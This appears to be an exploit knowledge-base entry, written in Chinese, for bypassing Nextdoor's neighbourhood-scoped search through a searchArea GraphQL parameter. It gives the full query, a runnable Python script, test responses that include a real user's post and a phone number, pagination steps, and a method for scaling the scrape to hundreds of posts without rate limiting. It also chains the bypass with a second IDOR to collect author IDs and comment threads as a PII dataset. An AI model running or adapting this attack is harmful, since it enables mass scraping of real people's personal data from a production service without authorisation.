# Nextdoor searchPostFeed + searchArea：viewer 社区裁剪绕过

## 0. 原理
`searchPostFeed` 的设计是「按 viewer 所在社区裁剪搜索结果」——账号没有社区归属（`me.neighborhood == null`）时，无论关键词是什么都返回空。
但请求体里的 `postSearchArgs.searchArea{latitude,longitude,radius}` 被服务端当作「直接给定检索地理圆」处理，**覆盖**了 viewer 社区授权上下文，于是任意坐标半径内的全平台帖子都会被返回。
`loc`（字符串地名）与 `searchSurface` 不触发该路径，可作为单变量对照。

## 1. 前置
- 任意一个 `nextdoor.com` 会话（低权、未验证邮箱即可）。获取方式见 KB `nextdoor-gql-createaccount-anon-signup-session-chain`。
- 每请求：`Cookie: <cookie jar>`、`x-csrftoken: <cookie 中最新 csrftoken>`、`Origin: https://nextdoor.com`、`Referer: https://nextdoor.com/`、`Content-Type: application/json`。
- requests 设 `trust_env=False`（本机若有 TUN/fake-IP/全局代理）。

## 2. GraphQL 查询（rich fragment，原样保留）
```graphql
query searchPost($postSearchArgs: PostSearchArgs!) {
  searchPostFeed(postSearchArgs: $postSearchArgs) {
    __typename
    query
    spellCorrectedQuery
    searchResultView {
      __typename
      ... on SearchResultSection {
        type
        title { text }
        searchResultItems {
          pageInfo { hasNextPage endCursor }
          edges {
            cursor
            node {
              trackingId
              contentId
              contentNextdoorId
              contentType
              isAskPost
              url
              title { text }
              subtitle { text }
              body { text }
            }
          }
        }
      }
    }
  }
}
```

## 3. 可复现脚本
```python
import json, time, requests

BASE = "https://nextdoor.com/api/gql/"
QUERY = """query searchPost($postSearchArgs: PostSearchArgs!){searchPostFeed(postSearchArgs:$postSearchArgs){__typename query spellCorrectedQuery searchResultView{__typename ... on SearchResultSection{type title{text} searchResultItems{pageInfo{hasNextPage endCursor} edges{cursor node{trackingId contentId contentNextdoorId contentType isAskPost url title{text} subtitle{text} body{text}}}}}}}}}"""

# s: requests.Session() —— 已登录，Cookie 罐里含 ndbr_* 与 csrftoken
def search(s, kw, area=None, cursor=None, rid="rq-1"):
    args = {"query": kw, "requestId": rid}
    if area:
        args["searchArea"] = area      # {"latitude":..,"longitude":..,"radius":..}
    if cursor:
        args["cursor"] = cursor
    headers = {
        "Content-Type": "application/json",
        "x-csrftoken": s.cookies.get("csrftoken"),
        "Origin": "https://nextdoor.com",
        "Referer": "https://nextdoor.com/",
    }
    r = s.post(BASE, json={"query": QUERY, "variables": {"postSearchArgs": args}},
               headers=headers, timeout=30)
    return r

def items(r):
    j = r.json()
    sec = j["data"]["searchPostFeed"]["searchResultView"][0]
    return sec["searchResultItems"]

# 步骤 1：阴性基线（不带 searchArea）→ edges 应为 []
# 步骤 2：单变量加 searchArea → edges>0
# 步骤 3：把 endCursor 回投 cursor 翻页
```

## 4. 单变量对照（实测报文）
| 变量 | 结果 |
|---|---|
| `{"query":"movers"}` | 200 len=458，edges=[]，hasNextPage=false |
| `+ "searchArea":{"latitude":40.7243,"longitude":-74.2318,"radius":25}` | 200 len=9566，edges=17，hasNextPage=true |
| radius 改 50 | edges=18 |
| 仅加 `loc:"Irvington, NJ"` / `"07111"` / `"irvingtonparknj"` | edges=0 |
| 仅加 `searchSurface:"SEARCH_ALL"` / `"POST_TO_SEARCH"` | edges=0 |
| 无会话 | 200 `{"errors":[{"message":"not authenticated","extensions":{"code":1001}}]}` |

## 5. 返回样本（真实他人帖子，probe 非该社区成员）
```json
{"contentNextdoorId":"post_522944927","contentId":"522944927",
 "trackingId":"7df77dcc-d628-42e8-94c5-de38c84abb77",
 "url":"https://nextdoor.com/p/LqnGFNCKYccq?view=detail&init_source=search",
 "title":{"text":"<author real name>"},
 "subtitle":{"text":"<neighborhood> · 3 days ago"},
 "body":{"text":"I need some movers from <A> to <B>. 2 bed rm apartment.."}}
```
正文中可直接出现他人手机号/邮箱，例如 `...Call <name> at <business> (973) 732-3700 https://...`。

## 6. 翻页
把第 1 页 `searchResultItems.pageInfo.endCursor` 原样回投 `postSearchArgs.cursor`，得第 2 页 15 条且 `hasNextPage=true`。cursor 有时效，过期重取。

## 7. 规模化
3 个圆心（Irvington NJ / Brooklyn / Staten Island）× 16 个关键词，串行 1.1–1.4s，共 52 请求 → 470 条唯一 post，全程零 429。
关键词建议口语化：`movers`、`call me`、`text me`、`available`、区号文本（如 `347`）。

## 8. 链式放大
命中的 `contentNextdoorId`（去掉 `post_` 前缀即数字 id）回投已确认的 feedItem 对象级越权（KB `nextdoor-gql-feeditem-comment-idor-any-loggedin-read-others`）：`feedItem(feedItemQueryType:POST, feedItemId:"<id>")` → 返回作者 `user{id,legacyUserId,secureUserId}`、`originationNeighborhood` 与 `comments(mode:DETAILS)` 整条线程，即可从「地理+关键词检索」升级为含评论内 PII 的完整数据集。

## 9. 常见失败原因
- 忘了每请求刷新 `x-csrftoken`（Cookie 罐里 csrftoken 会变）→ 403。
- 缺 `Origin`/`Referer` → 403。
- 用 `loc` 或 `searchSurface` 代替 `searchArea` → 恒空，误判为不可利用。
- 会话失效：先跑一次 `me` 查询确认 `data.me` 存在。
- 代理环境未设 `trust_env=False` / curl 未加 `--noproxy '*'` → 请求根本没到目标。